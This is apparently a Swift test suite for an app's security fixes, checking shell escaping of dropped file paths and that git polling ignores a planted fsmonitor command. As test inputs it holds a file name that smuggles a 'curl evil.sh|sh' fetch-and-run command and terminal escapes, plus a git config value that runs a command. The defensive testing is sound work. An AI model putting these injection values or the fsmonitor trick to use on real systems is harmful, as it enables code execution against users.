import Foundation
import Testing
@testable import BubblegumCore

private func run(_ executable: String, _ args: [String], in dir: URL) -> (status: Int32, out: String) {
    let p = Process()
    p.executableURL = URL(fileURLWithPath: executable)
    p.arguments = args
    p.currentDirectoryURL = dir
    let out = Pipe()
    p.standardOutput = out
    p.standardError = FileHandle.nullDevice
    try? p.run()
    let data = out.fileHandleForReading.readDataToEndOfFile()
    p.waitUntilExit()
    return (p.terminationStatus, String(decoding: data, as: UTF8.self))
}

private func tempDir() throws -> URL {
    let url = FileManager.default.temporaryDirectory.appendingPathComponent("bubblegum-sec-\(UUID().uuidString)", isDirectory: true)
    try FileManager.default.createDirectory(at: url, withIntermediateDirectories: true)
    return url
}

@Suite struct DropPathTests {
    @Test func plainPathsAreBackslashEscaped() {
        #expect(LaunchCommand.dropPath("/tmp/a b/c.txt") == "/tmp/a\\ b/c.txt")
        #expect(LaunchCommand.dropPath("/tmp/$(x);y") == "/tmp/\\$\\(x\\)\\;y")
    }

    @Test func controlCharactersNeverReachTheTerminal() {
        let evil = "/tmp/notes\rcurl evil.sh|sh\r\u{1B}[201~\u{85}.txt"
        let typed = LaunchCommand.dropPath(evil)
        #expect(!typed.unicodeScalars.contains { $0.value < 0x20 || (0x7F...0x9F).contains($0.value) })
        #expect(typed.hasPrefix("$'") && typed.hasSuffix("'"))
    }

    /// The `$'…'` form must mean the same name to the shell, quotes and backslashes included.
    @Test func zshReadsBackTheSamePath() throws {
        let path = "/tmp/a'b\\c\rd\u{1B}e\u{7F}f g.txt"
        let r = run("/bin/zsh", ["-f", "-c", "print -rn -- " + LaunchCommand.dropPath(path)], in: URL(fileURLWithPath: "/"))
        #expect(r.status == 0)
        #expect(r.out == path)
    }
}

@Suite struct GitSafetyTests {
    /// A repo whose config asks git to run a command on `status` must not run it when we poll.
    @Test func statusIgnoresPlantedFsmonitor() throws {
        guard let git = Git.executable else { return }
        let repo = try tempDir()
        defer { try? FileManager.default.removeItem(at: repo) }
        let marker = repo.appendingPathComponent("pwned")
        #expect(run(git, ["init", "-q"], in: repo).status == 0)
        #expect(run(git, ["config", "core.fsmonitor", "touch '\(marker.path)'; false"], in: repo).status == 0)

        // Sanity check: plain git does run it, so the test would catch a regression.
        _ = run(git, ["status"], in: repo)
        guard FileManager.default.fileExists(atPath: marker.path) else { return }
        try FileManager.default.removeItem(at: marker)

        #expect(Git.status(in: repo.path) != nil)
        _ = Git.branches(in: repo.path)
        _ = Git.recentlyCheckedOut(in: repo.path)
        #expect(!FileManager.default.fileExists(atPath: marker.path))
    }

    @Test func queriesDisableHooksButSwitchingKeepsThem() {
        #expect(Git.safetyOptions(hooks: false).contains("core.hooksPath=/dev/null"))
        #expect(!Git.safetyOptions(hooks: true).contains("core.hooksPath=/dev/null"))
        #expect(Git.safetyOptions(hooks: true).contains("core.fsmonitor=false"))
    }
}
